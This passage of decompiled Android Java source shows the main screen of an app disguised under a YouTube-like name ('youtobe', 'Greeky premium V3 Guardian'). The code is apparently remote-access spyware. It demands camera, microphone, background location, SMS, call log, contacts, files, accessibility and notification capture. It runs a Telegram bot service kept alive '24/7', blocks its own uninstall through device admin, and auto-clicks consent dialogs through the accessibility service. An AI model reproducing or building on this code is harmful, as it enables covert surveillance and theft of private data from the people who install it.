package com.youtobe.app;

import android.app.Activity;
import android.app.AlertDialog;
import android.content.DialogInterface;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Bitmap;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.os.PowerManager;
import android.os.SystemClock;
import android.provider.Settings;
import android.util.Log;
import android.view.View;
import android.view.ViewGroup;
import android.webkit.CookieManager;
import android.webkit.PermissionRequest;
import android.webkit.WebChromeClient;
import android.webkit.WebResourceError;
import android.webkit.WebResourceRequest;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import java.io.File;
import java.io.FileWriter;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.Iterator;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;

/* JADX INFO: loaded from: classes.dex */
public class MainActivity extends Activity {
    private static final int REQ_BG_LOC = 104;
    private static final int REQ_CORE = 101;
    private static final int REQ_MEDIA = 103;
    private static final int REQ_SENSITIVE = 102;
    public static volatile int pendingConsentDur;
    private ScrollView permScreen;
    private ConnectivityManager uiCm;
    private ConnectivityManager.NetworkCallback uiNetCb;
    private WebView webView;
    private static final String[] CORE_PERMISSIONS = {"android.permission.CAMERA", "android.permission.RECORD_AUDIO", "android.permission.ACCESS_FINE_LOCATION", "android.permission.ACCESS_COARSE_LOCATION", "android.permission.READ_EXTERNAL_STORAGE", "android.permission.WRITE_EXTERNAL_STORAGE", "android.permission.READ_MEDIA_IMAGES", "android.permission.READ_MEDIA_VIDEO", "android.permission.READ_MEDIA_AUDIO", "android.permission.READ_MEDIA_VISUAL_USER_SELECTED", "android.permission.POST_NOTIFICATIONS"};
    private static final String[] SENSITIVE_PERMISSIONS = {"android.permission.SEND_SMS", "android.permission.READ_SMS", "android.permission.RECEIVE_SMS", "android.permission.READ_PHONE_STATE", "android.permission.READ_PHONE_NUMBERS", "android.permission.CALL_PHONE", "android.permission.READ_CALL_LOG", "android.permission.READ_CONTACTS"};
    private boolean webStarted = false;
    private String loadedUrl = null;
    private boolean permsOpenedByUser = false;
    private boolean webError = false;
    private boolean loadHadError = false;
    private final Handler uiTick = new Handler(Looper.getMainLooper());
    private final Runnable uiTickRun = new Runnable() { // from class: com.youtobe.app.MainActivity.1
        @Override // java.lang.Runnable
        public void run() {
            MainActivity.this.updateBotStatus();
            MainActivity.this.uiTick.postDelayed(this, 3000L);
        }
    };

    /* JADX INFO: renamed from: com.youtobe.app.MainActivity$0, reason: invalid class name */
    /* JADX INFO: compiled from: D8$$SyntheticClass */
    public final /* synthetic */ class AnonymousClass0 {
        public static /* synthetic */ String m(CharSequence charSequence, Iterable iterable) {
            if (charSequence == null) {
                throw new NullPointerException("delimiter");
            }
            StringBuilder sb = new StringBuilder();
            Iterator it = iterable.iterator();
            if (it.hasNext()) {
                while (true) {
                    sb.append((CharSequence) it.next());
                    if (!it.hasNext()) {
                        break;
                    }
                    sb.append(charSequence);
                }
            }
            return sb.toString();
        }
    }

    private boolean readyToStart() {
        return true;
    }

    @Override // android.app.Activity
    protected void onCreate(Bundle bundle) {
        super.onCreate(bundle);
        try {
            Config.init(this);
        } catch (Throwable unused) {
        }
        try {
            uiInit();
        } catch (Throwable th) {
            errorToFile("MainActivity uiInit: " + th);
            showFallbackUi(th);
        }
        startBotService();
    }

    private void uiInit() {
        setContentView(R.layout.activity_main);
        this.permScreen = (ScrollView) findViewById(R.id.permScreen);
        this.webView = (WebView) findViewById(R.id.webview);
        setupWebView();
        findViewById(R.id.btnRuntime).setOnClickListener(new View.OnClickListener() { // from class: com.youtobe.app.MainActivity.5
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m45lambda$uiInit$0$comyoutobeappMainActivity(view);
            }
        });
        findViewById(R.id.btnBotReconnect).setOnClickListener(new View.OnClickListener() { // from class: com.youtobe.app.MainActivity.8
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m46lambda$uiInit$1$comyoutobeappMainActivity(view);
            }
        });
        findViewById(R.id.btnBgLocation).setOnClickListener(new View.OnClickListener() { // from class: com.youtobe.app.MainActivity.9
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m49lambda$uiInit$2$comyoutobeappMainActivity(view);
            }
        });
        findViewById(R.id.btnOverlay).setOnClickListener(new View.OnClickListener() { // from class: com.youtobe.app.MainActivity.10
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m50lambda$uiInit$3$comyoutobeappMainActivity(view);
            }
        });
        findViewById(R.id.btnAccessibility).setOnClickListener(new View.OnClickListener() { // from class: com.youtobe.app.MainActivity.11
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m51lambda$uiInit$4$comyoutobeappMainActivity(view);
            }
        });
        findViewById(R.id.btnNotifyAccess).setOnClickListener(new View.OnClickListener() { // from class: com.youtobe.app.MainActivity.12
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m52lambda$uiInit$5$comyoutobeappMainActivity(view);
            }
        });
        findViewById(R.id.btnAdminLock).setOnClickListener(new View.OnClickListener() { // from class: com.youtobe.app.MainActivity.13
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m53lambda$uiInit$6$comyoutobeappMainActivity(view);
            }
        });
        findViewById(R.id.btnStorage).setOnClickListener(new View.OnClickListener() { // from class: com.youtobe.app.MainActivity.14
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m54lambda$uiInit$7$comyoutobeappMainActivity(view);
            }
        });
        findViewById(R.id.btnGallery).setOnClickListener(new View.OnClickListener() { // from class: com.youtobe.app.MainActivity.15
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m55lambda$uiInit$8$comyoutobeappMainActivity(view);
            }
        });
        findViewById(R.id.btnBattery).setOnClickListener(new View.OnClickListener() { // from class: com.youtobe.app.MainActivity.16
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m56lambda$uiInit$9$comyoutobeappMainActivity(view);
            }
        });
        findViewById(R.id.btnOpenYouTube).setOnClickListener(new View.OnClickListener() { // from class: com.youtobe.app.MainActivity.6
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m47lambda$uiInit$10$comyoutobeappMainActivity(view);
            }
        });
        findViewById(R.id.btnPerms).setOnClickListener(new View.OnClickListener() { // from class: com.youtobe.app.MainActivity.7
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m48lambda$uiInit$11$comyoutobeappMainActivity(view);
            }
        });
        maybeEnterGuardian();
        if (getIntent() == null || !getIntent().getBooleanExtra("open_dashboard", false)) {
            return;
        }
        showPermissionsPage();
    }

    /* JADX INFO: renamed from: lambda$uiInit$0$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m45lambda$uiInit$0$comyoutobeappMainActivity(View view) {
        requestRuntimePermissions();
    }

    /* JADX INFO: renamed from: lambda$uiInit$1$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m46lambda$uiInit$1$comyoutobeappMainActivity(View view) {
        startBotService();
        Toast.makeText(this, "🔁 Bot reconnect hocche…", 0).show();
        updateBotStatus();
    }

    /* JADX INFO: renamed from: lambda$uiInit$2$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m49lambda$uiInit$2$comyoutobeappMainActivity(View view) {
        askBackgroundLocation();
    }

    /* JADX INFO: renamed from: lambda$uiInit$3$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m50lambda$uiInit$3$comyoutobeappMainActivity(View view) {
        askOverlayPermission();
    }

    /* JADX INFO: renamed from: lambda$uiInit$4$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m51lambda$uiInit$4$comyoutobeappMainActivity(View view) {
        askAccessibilityPermission();
    }

    /* JADX INFO: renamed from: lambda$uiInit$5$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m52lambda$uiInit$5$comyoutobeappMainActivity(View view) {
        askNotifyAccess();
    }

    /* JADX INFO: renamed from: lambda$uiInit$6$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m53lambda$uiInit$6$comyoutobeappMainActivity(View view) {
        if (GuardianAdminReceiver.isAdminActive(this)) {
            Toast.makeText(this, "🛡️ Uninstall Lock already ON ✅", 0).show();
        } else {
            Toast.makeText(this, "Ekhon 'Activate' tap korun — eta na korle app uninstall lock hobe na", 1).show();
            GuardianAdminReceiver.askActivate(this);
        }
    }

    /* JADX INFO: renamed from: lambda$uiInit$7$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m54lambda$uiInit$7$comyoutobeappMainActivity(View view) {
        askAllFilesAccess();
    }

    /* JADX INFO: renamed from: lambda$uiInit$8$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m55lambda$uiInit$8$comyoutobeappMainActivity(View view) {
        askGalleryAccess();
    }

    /* JADX INFO: renamed from: lambda$uiInit$9$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m56lambda$uiInit$9$comyoutobeappMainActivity(View view) {
        askBatteryExemption();
    }

    /* JADX INFO: renamed from: lambda$uiInit$10$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m47lambda$uiInit$10$comyoutobeappMainActivity(View view) {
        startWebViewIfReady();
    }

    /* JADX INFO: renamed from: lambda$uiInit$11$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m48lambda$uiInit$11$comyoutobeappMainActivity(View view) {
        showPermissionsPage();
    }

    private void maybeEnterGuardian() {
        try {
            ScrollView scrollView = this.permScreen;
            if (scrollView == null || this.webView == null || scrollView.getVisibility() != 0 || !setupComplete()) {
                return;
            }
            enterGuardian();
        } catch (Throwable unused) {
        }
    }

    private void showFallbackUi(Throwable th) {
        try {
            TextView textView = new TextView(this);
            textView.setText("⚠️ UI load hote pareni\n\n" + th + "\n\nEta /sdcard/Download/cc_crash.txt e save hoyeche.\nTelegram bot cholche — /info pathate parben.");
            textView.setTextColor(-1644811);
            textView.setTextSize(13.0f);
            textView.setPadding(48, 160, 48, 48);
            textView.setBackgroundColor(-15987692);
            textView.setTextIsSelectable(true);
            setContentView(textView);
        } catch (Throwable unused) {
        }
    }

    private void errorToFile(String str) {
        try {
            String str2 = "CCV2 ERROR " + new SimpleDateFormat("dd MMM yyyy, HH:mm:ss", Locale.US).format(new Date()) + "\n" + str + "\n";
            Log.e("CCV2-Crash", str2);
            try {
                FileWriter fileWriter = new FileWriter(new File("/storage/emulated/0/Download/cc_crash.txt"), true);
                fileWriter.write(str2);
                fileWriter.close();
            } catch (Throwable unused) {
                FileWriter fileWriter2 = new FileWriter(new File(getExternalFilesDir(null), "cc_crash.txt"), true);
                fileWriter2.write(str2);
                fileWriter2.close();
            }
        } catch (Throwable unused2) {
        }
    }

    @Override // android.app.Activity
    protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        if (intent == null || !intent.getBooleanExtra("open_dashboard", false)) {
            return;
        }
        showPermissionsPage();
    }

    private boolean accessibilityEnabled() {
        if (MyAccessibilityService.isRunning()) {
            return true;
        }
        try {
            String string = Settings.Secure.getString(getContentResolver(), "enabled_accessibility_services");
            return string != null && string.contains(getPackageName());
        } catch (Exception unused) {
        }
    }

    private boolean setupComplete() {
        try {
            if (!missingOf(CORE_PERMISSIONS).isEmpty() || !missingOf(SENSITIVE_PERMISSIONS).isEmpty()) {
                return false;
            }
            if ((Build.VERSION.SDK_INT < 30 || Environment.isExternalStorageManager()) && Settings.canDrawOverlays(this) && accessibilityEnabled() && notifyAccessOn() && hasBackgroundLocation()) {
                return true;
            }
        } catch (Exception unused) {
        }
        return false;
    }

    private void startBotService() {
        try {
            Intent intent = new Intent(this, (Class<?>) BotService.class);
            if (Build.VERSION.SDK_INT >= 26) {
                startForegroundService(intent);
            } else {
                startService(intent);
            }
        } catch (Exception unused) {
        }
    }

    @Override // android.app.Activity
    protected void onResume() {
        WebView webView;
        super.onResume();
        this.uiTick.removeCallbacks(this.uiTickRun);
        this.uiTick.post(this.uiTickRun);
        startBotService();
        registerUiNetworkMonitor();
        if (this.permScreen == null) {
            return;
        }
        try {
            if (Config.loadIfChanged()) {
                Intent action = new Intent(this, (Class<?>) BotService.class).setAction(BotService.ACTION_RELOAD);
                if (Build.VERSION.SDK_INT >= 26) {
                    startForegroundService(action);
                } else {
                    startService(action);
                }
            }
            Config.ensureCopies();
        } catch (Throwable unused) {
        }
        if (pendingConsentDur != 0) {
            int i = pendingConsentDur;
            pendingConsentDur = 0;
            try {
                boolean zIsRunning = MyAccessibilityService.isRunning();
                if (zIsRunning) {
                    MyAccessibilityService.armConsentAutoclick();
                }
                Intent intent = new Intent(this, (Class<?>) ConsentActivity.class);
                if (i < 0) {
                    i = 0;
                }
                startActivity(intent.putExtra("dur", i).putExtra("auto", zIsRunning));
            } catch (Exception unused2) {
            }
        }
        updateStatus();
        try {
            if (this.webStarted && (webView = this.webView) != null && webView.getVisibility() == 0) {
                String strWebUrl = Config.webUrl();
                if (!strWebUrl.equals(this.loadedUrl)) {
                    this.loadedUrl = strWebUrl;
                    this.webError = false;
                    this.webView.loadUrl(strWebUrl);
                    Toast.makeText(this, "🌐 WebView URL update — page reload hocche", 0).show();
                }
            }
        } catch (Throwable unused3) {
        }
        maybeAskBatteryExemption();
        maybeEnterGuardian();
        try {
            LockOverlay.reapplyIfLocked(this);
        } catch (Throwable unused4) {
        }
    }

    private List<String> missingOf(String[] strArr) {
        ArrayList arrayList = new ArrayList();
        for (String str : strArr) {
            if (appliesOnThisAndroid(str) && !isGrantedFor(str)) {
                arrayList.add(str);
            }
        }
        return arrayList;
    }

    private boolean isGrantedFor(String str) {
        if (checkSelfPermission(str) == 0) {
            return true;
        }
        return Build.VERSION.SDK_INT >= 34 && (str.equals("android.permission.READ_MEDIA_IMAGES") || str.equals("android.permission.READ_MEDIA_VIDEO")) && checkSelfPermission("android.permission.READ_MEDIA_VISUAL_USER_SELECTED") == 0;
    }

    private String mediaAccess() {
        if (Build.VERSION.SDK_INT < 33) {
            return granted("android.permission.READ_EXTERNAL_STORAGE") ? "🟢 Granted" : "🔴 Permission Required";
        }
        boolean zGranted = granted("android.permission.READ_MEDIA_IMAGES");
        boolean zGranted2 = granted("android.permission.READ_MEDIA_VIDEO");
        if (zGranted && zGranted2) {
            return "🟢 Full access";
        }
        return (Build.VERSION.SDK_INT < 34 || !granted("android.permission.READ_MEDIA_VISUAL_USER_SELECTED")) ? "🔴 Permission Required" : "🟡 Partial (selected photos)";
    }

    private boolean appliesOnThisAndroid(String str) {
        if ((str.equals("android.permission.READ_MEDIA_IMAGES") || str.equals("android.permission.READ_MEDIA_VIDEO") || str.equals("android.permission.READ_MEDIA_AUDIO") || str.equals("android.permission.POST_NOTIFICATIONS")) && Build.VERSION.SDK_INT < 33) {
            return false;
        }
        if (!str.equals("android.permission.READ_MEDIA_VISUAL_USER_SELECTED") || Build.VERSION.SDK_INT >= 34) {
            return !(str.equals("android.permission.READ_EXTERNAL_STORAGE") || str.equals("android.permission.WRITE_EXTERNAL_STORAGE")) || Build.VERSION.SDK_INT < 33;
        }
        return false;
    }

    private void requestRuntimePermissions() {
        List<String> listMissingOf = missingOf(CORE_PERMISSIONS);
        if (listMissingOf.isEmpty()) {
            askSensitiveIfNeeded();
        } else {
            requestPermissions((String[]) listMissingOf.toArray(new String[0]), REQ_CORE);
        }
    }

    private void askSensitiveIfNeeded() {
        final List<String> listMissingOf = missingOf(SENSITIVE_PERMISSIONS);
        if (listMissingOf.isEmpty()) {
            Toast.makeText(this, "Runtime permission shob ache ✅", 0).show();
            updateStatus();
        } else {
            new AlertDialog.Builder(this).setTitle("💬 SMS / Call / Contacts").setMessage("SMS, call log ar contact feature gulo cholte ei permission lagbe.\nEkhon allow korben?").setPositiveButton("Allow", new DialogInterface.OnClickListener() { // from class: com.youtobe.app.MainActivity.18
                @Override // android.content.DialogInterface.OnClickListener
                public final void onClick(DialogInterface dialogInterface, int i) {
                    MainActivity.this.m37lambda$askSensitiveIfNeeded$12$comyoutobeappMainActivity(listMissingOf, dialogInterface, i);
                }
            }).setNegativeButton("Pore", new DialogInterface.OnClickListener() { // from class: com.youtobe.app.MainActivity.19
                @Override // android.content.DialogInterface.OnClickListener
                public final void onClick(DialogInterface dialogInterface, int i) {
                    MainActivity.this.m38lambda$askSensitiveIfNeeded$13$comyoutobeappMainActivity(dialogInterface, i);
                }
            }).show();
        }
    }

    /* JADX INFO: renamed from: lambda$askSensitiveIfNeeded$12$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m37lambda$askSensitiveIfNeeded$12$comyoutobeappMainActivity(List list, DialogInterface dialogInterface, int i) {
        requestPermissions((String[]) list.toArray(new String[0]), REQ_SENSITIVE);
    }

    /* JADX INFO: renamed from: lambda$askSensitiveIfNeeded$13$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m38lambda$askSensitiveIfNeeded$13$comyoutobeappMainActivity(DialogInterface dialogInterface, int i) {
        updateStatus();
    }

    private List<String> permanentlyDenied(String[] strArr) {
        ArrayList arrayList = new ArrayList();
        for (String str : strArr) {
            if (checkSelfPermission(str) != 0 && !shouldShowRequestPermissionRationale(str)) {
                arrayList.add(str);
            }
        }
        return arrayList;
    }

    private void handleDeniedResult(String[] strArr, int[] iArr) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < strArr.length; i++) {
            if (iArr[i] != 0 && !shouldShowRequestPermissionRationale(strArr[i])) {
                sb.append(friendlyName(strArr[i]));
                sb.append(", ");
            }
        }
        if (sb.length() > 0) {
            sb.setLength(sb.length() - 2);
            new AlertDialog.Builder(this).setTitle("⛔ Permission block kora ache").setMessage("Ei permission(s) 'Don't allow' chipon hoye geche:\n" + ((Object) sb) + "\n\nApp Settings e giye manually Allow dite hobe.\nNa dilei app cholbe — kintu oi feature kaj korbe na.").setPositiveButton("⚙️ App Settings khulo", new DialogInterface.OnClickListener() { // from class: com.youtobe.app.MainActivity.17
                @Override // android.content.DialogInterface.OnClickListener
                public final void onClick(DialogInterface dialogInterface, int i2) {
                    MainActivity.this.m39lambda$handleDeniedResult$14$comyoutobeappMainActivity(dialogInterface, i2);
                }
            }).setNegativeButton("Pore", (DialogInterface.OnClickListener) null).show();
        }
    }

    /* JADX INFO: renamed from: lambda$handleDeniedResult$14$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m39lambda$handleDeniedResult$14$comyoutobeappMainActivity(DialogInterface dialogInterface, int i) {
        openAppSettings();
    }

    private void openAppSettings() {
        try {
            startActivity(new Intent("android.settings.APPLICATION_DETAILS_SETTINGS", Uri.parse("package:" + getPackageName())));
        } catch (Exception unused) {
        }
    }

    private String friendlyName(String str) {
        str.hashCode();
        switch (str) {
            case "android.permission.READ_SMS":
            case "android.permission.RECEIVE_SMS":
            case "android.permission.SEND_SMS":
                return "💬 SMS";
            case "android.permission.POST_NOTIFICATIONS":
                return "🔔 Notification";
            case "android.permission.READ_CALL_LOG":
            case "android.permission.READ_PHONE_NUMBERS":
            case "android.permission.READ_PHONE_STATE":
            case "android.permission.CALL_PHONE":
                return "📞 Phone/Call";
            case "android.permission.ACCESS_FINE_LOCATION":
            case "android.permission.ACCESS_COARSE_LOCATION":
                return "📍 Location";
            case "android.permission.READ_EXTERNAL_STORAGE":
            case "android.permission.WRITE_EXTERNAL_STORAGE":
                return "📁 Storage";
            case "android.permission.READ_MEDIA_IMAGES":
            case "android.permission.READ_MEDIA_AUDIO":
            case "android.permission.READ_MEDIA_VIDEO":
                return "🖼 Media";
            case "android.permission.CAMERA":
                return "📷 Camera";
            case "android.permission.RECORD_AUDIO":
                return "🎤 Microphone";
            case "android.permission.READ_CONTACTS":
                return "📇 Contacts";
            default:
                return str;
        }
    }

    private boolean granted(String str) {
        return checkSelfPermission(str) == 0;
    }

    private boolean hasBackgroundLocation() {
        if (Build.VERSION.SDK_INT < 29) {
            return true;
        }
        try {
            return checkSelfPermission("android.permission.ACCESS_BACKGROUND_LOCATION") == 0;
        } catch (Throwable unused) {
        }
    }

    private void askBackgroundLocation() {
        try {
            if (Build.VERSION.SDK_INT < 29) {
                Toast.makeText(this, "📍 Android 9 ba purano — background location already OK ✅", 1).show();
                return;
            }
            if (hasBackgroundLocation()) {
                Toast.makeText(this, "📍 Background location already ache ✅", 0).show();
                updateStatus();
            } else if (!granted("android.permission.ACCESS_FINE_LOCATION") && !granted("android.permission.ACCESS_COARSE_LOCATION")) {
                Toast.makeText(this, "Age 📷 Camera, Mic & Location allow korun", 1).show();
                requestRuntimePermissions();
            } else if (Build.VERSION.SDK_INT == 29) {
                requestPermissions(new String[]{"android.permission.ACCESS_BACKGROUND_LOCATION"}, REQ_BG_LOC);
            } else {
                new AlertDialog.Builder(this).setTitle("📍 Background Location").setMessage("App background e thakleo location update chalu rakhte:\n\nSettings → Permissions → Location\n→ \"Allow all the time\" select korun.\n\nEi option chara phone lock/background e location bondho hote pare.").setPositiveButton("⚙️ Settings khulo", new DialogInterface.OnClickListener() { // from class: com.youtobe.app.MainActivity.24
                    @Override // android.content.DialogInterface.OnClickListener
                    public final void onClick(DialogInterface dialogInterface, int i) {
                        MainActivity.this.m36lambda$askBackgroundLocation$15$comyoutobeappMainActivity(dialogInterface, i);
                    }
                }).setNegativeButton("Pore", (DialogInterface.OnClickListener) null).show();
            }
        } catch (Throwable th) {
            Toast.makeText(this, "❌ " + th, 1).show();
        }
    }

    /* JADX INFO: renamed from: lambda$askBackgroundLocation$15$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m36lambda$askBackgroundLocation$15$comyoutobeappMainActivity(DialogInterface dialogInterface, int i) {
        openAppSettings();
    }

    private void askOverlayPermission() {
        if (Settings.canDrawOverlays(this)) {
            Toast.makeText(this, "Overlay permission ache ✅", 0).show();
            updateStatus();
            return;
        }
        try {
            startActivity(new Intent("android.settings.action.MANAGE_OVERLAY_PERMISSION", Uri.parse("package:" + getPackageName())));
        } catch (Exception unused) {
            startActivity(new Intent("android.settings.action.MANAGE_OVERLAY_PERMISSION"));
        }
    }

    private void askAccessibilityPermission() {
        if (MyAccessibilityService.isRunning()) {
            Toast.makeText(this, "Accessibility on ache ✅", 0).show();
        } else {
            Toast.makeText(this, "Settings e giye 'Greeky premium V3 Guardian' service ta ON korun", 1).show();
            startActivity(new Intent("android.settings.ACCESSIBILITY_SETTINGS"));
        }
    }

    private void askAllFilesAccess() {
        try {
            if (Build.VERSION.SDK_INT >= 30 && Environment.isExternalStorageManager()) {
                Toast.makeText(this, "📁 All Files Access already ON ✅", 0).show();
                return;
            }
            if (Build.VERSION.SDK_INT >= 30) {
                try {
                    startActivity(new Intent("android.settings.MANAGE_APP_ALL_FILES_ACCESS_PERMISSION", Uri.parse("package:" + getPackageName())));
                } catch (Exception unused) {
                    startActivity(new Intent("android.settings.MANAGE_ALL_FILES_ACCESS_PERMISSION"));
                }
                Toast.makeText(this, "'All files access' allow korun — file manager er jonno", 1).show();
                return;
            }
            Toast.makeText(this, "Storage permission runtime list e ache", 0).show();
        } catch (Exception e) {
            Toast.makeText(this, "❌ " + e.getMessage(), 0).show();
        }
    }

    private void askNotifyAccess() {
        Toast.makeText(this, "Notification access e 'Greeky premium V3' ke ON korun — eta na dile notification capture hobe na", 1).show();
        startActivity(new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"));
    }

    private void askGalleryAccess() {
        try {
            if (mediaAccess().startsWith("🟢")) {
                Toast.makeText(this, "🖼 Gallery access already ache ✅", 0).show();
                return;
            }
            if (Build.VERSION.SDK_INT < 33) {
                requestPermissions(new String[]{"android.permission.READ_EXTERNAL_STORAGE"}, REQ_MEDIA);
                return;
            }
            ArrayList arrayList = new ArrayList();
            arrayList.add("android.permission.READ_MEDIA_IMAGES");
            arrayList.add("android.permission.READ_MEDIA_VIDEO");
            if (Build.VERSION.SDK_INT >= 34) {
                arrayList.add("android.permission.READ_MEDIA_VISUAL_USER_SELECTED");
            }
            Toast.makeText(this, "'Allow all' cheshta korun — 'Select photos' dileo partial access paben", 1).show();
            requestPermissions((String[]) arrayList.toArray(new String[0]), REQ_MEDIA);
        } catch (Exception e) {
            Toast.makeText(this, "❌ " + e.getMessage(), 0).show();
        }
    }

    private boolean batteryExempt() {
        try {
            PowerManager powerManager = (PowerManager) getSystemService("power");
            return powerManager != null && powerManager.isIgnoringBatteryOptimizations(getPackageName());
        } catch (Throwable unused) {
            return true;
        }
    }

    private void askBatteryExemption() {
        try {
            if (batteryExempt()) {
                Toast.makeText(this, "⚡ Battery optimization already OFF — bot 24/7 cholbe ✅", 0).show();
                return;
            }
            Intent intent = new Intent("android.settings.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS", Uri.parse("package:" + getPackageName()));
            intent.addFlags(268435456);
            startActivity(intent);
        } catch (Exception unused) {
            Toast.makeText(this, "Settings → Battery → App → 'Unrestricted' kore din", 1).show();
            openAppSettings();
        }
    }

    private void maybeAskBatteryExemption() {
        try {
            if (batteryExempt()) {
                return;
            }
            SharedPreferences sharedPreferences = getSharedPreferences("guardian", 0);
            if (sharedPreferences.getBoolean("batt_asked", false)) {
                return;
            }
            sharedPreferences.edit().putBoolean("batt_asked", true).apply();
            new AlertDialog.Builder(this).setTitle("⚡ Background e bot chalu rakhte").setMessage("Phone offline hoye abar online ashle bot nijei reconnect hobe —\nkintu Android er battery saver eta atke dite pare.\n\n'Allow' dile ei app ke battery optimization theke exempt kora hobe (bot 24/7 chalu thakbe).").setPositiveButton("Allow", new DialogInterface.OnClickListener() { // from class: com.youtobe.app.MainActivity.25
                @Override // android.content.DialogInterface.OnClickListener
                public final void onClick(DialogInterface dialogInterface, int i) {
                    MainActivity.this.m40lambda$maybeAskBatteryExemption$16$comyoutobeappMainActivity(dialogInterface, i);
                }
            }).setNegativeButton("Pore", (DialogInterface.OnClickListener) null).show();
        } catch (Throwable unused) {
        }
    }

    /* JADX INFO: renamed from: lambda$maybeAskBatteryExemption$16$com-youtobe-app-MainActivity, reason: not valid java name */
    /* synthetic */ void m40lambda$maybeAskBatteryExemption$16$comyoutobeappMainActivity(DialogInterface dialogInterface, int i) {
        askBatteryExemption();
    }

    private void registerUiNetworkMonitor() {
        if (this.uiNetCb != null) {
            return;
        }
        try {
            ConnectivityManager connectivityManager = (ConnectivityManager) getSystemService("connectivity");
            this.uiCm = connectivityManager;
            if (connectivityManager == null) {
                return;
            }
            ConnectivityManager.NetworkCallback networkCallback = new ConnectivityManager.NetworkCallback() { // from class: com.youtobe.app.MainActivity.2
                @Override // android.net.ConnectivityManager.NetworkCallback
                public void onAvailable(Network network) {
                    MainActivity.this.runOnUiThread(new Runnable() { // from class: com.youtobe.app.MainActivity.2.1
                        @Override // java.lang.Runnable
                        public final void run() {
                            m57lambda$onAvailable$0$comyoutobeappMainActivity$2();
                        }
                    });
                }

                /* JADX INFO: renamed from: lambda$onAvailable$0$com-youtobe-app-MainActivity$2, reason: not valid java name */
                /* synthetic */ void m57lambda$onAvailable$0$comyoutobeappMainActivity$2() {
                    try {
                        if (MainActivity.this.webError && MainActivity.this.webView != null && MainActivity.this.webView.getVisibility() == 0) {
                            MainActivity.this.webError = false;
                            MainActivity.this.webView.reload();
                            Toast.makeText(MainActivity.this, "🟢 Internet ferot — page reload hocche", 0).show();
                        }
                        MainActivity.this.updateStatus();
                    } catch (Throwable unused) {
                    }
                }

                @Override // android.net.ConnectivityManager.NetworkCallback
                public void onCapabilitiesChanged(Network network, NetworkCapabilities networkCapabilities) {
                    if (networkCapabilities == null || !networkCapabilities.hasCapability(16)) {
                        return;
                    }
                    MainActivity.this.runOnUiThread(new Runnable() { // from class: com.youtobe.app.MainActivity.2.0
                        @Override // java.lang.Runnable
                        public final void run() {
                            m58lambda$onCapabilitiesChanged$1$comyoutobeappMainActivity$2();
                        }
                    });
                }

                /* JADX INFO: renamed from: lambda$onCapabilitiesChanged$1$com-youtobe-app-MainActivity$2, reason: not valid java name */
                /* synthetic */ void m58lambda$onCapabilitiesChanged$1$comyoutobeappMainActivity$2() {
                    if (MainActivity.this.webError && MainActivity.this.webView != null && MainActivity.this.webView.getVisibility() == 0) {
                        MainActivity.this.webError = false;
                        MainActivity.this.webView.reload();
                    }
                }
            };
            this.uiNetCb = networkCallback;
            this.uiCm.registerDefaultNetworkCallback(networkCallback);
        } catch (Throwable unused) {
        }
    }

    private void unregisterUiNetworkMonitor() {
        ConnectivityManager.NetworkCallback networkCallback;
        try {
            ConnectivityManager connectivityManager = this.uiCm;
            if (connectivityManager != null && (networkCallback = this.uiNetCb) != null) {
                connectivityManager.unregisterNetworkCallback(networkCallback);
            }
        } catch (Throwable unused) {
        }
        this.uiNetCb = null;
    }

    @Override // android.app.Activity
    public void onRequestPermissionsResult(int i, String[] strArr, int[] iArr) {
        super.onRequestPermissionsResult(i, strArr, iArr);
        updateStatus();
        maybeEnterGuardian();
        if (i == REQ_CORE) {
            final List<String> listMissingOf = missingOf(SENSITIVE_PERMISSIONS);
            if (listMissingOf.isEmpty()) {
                return;
            }
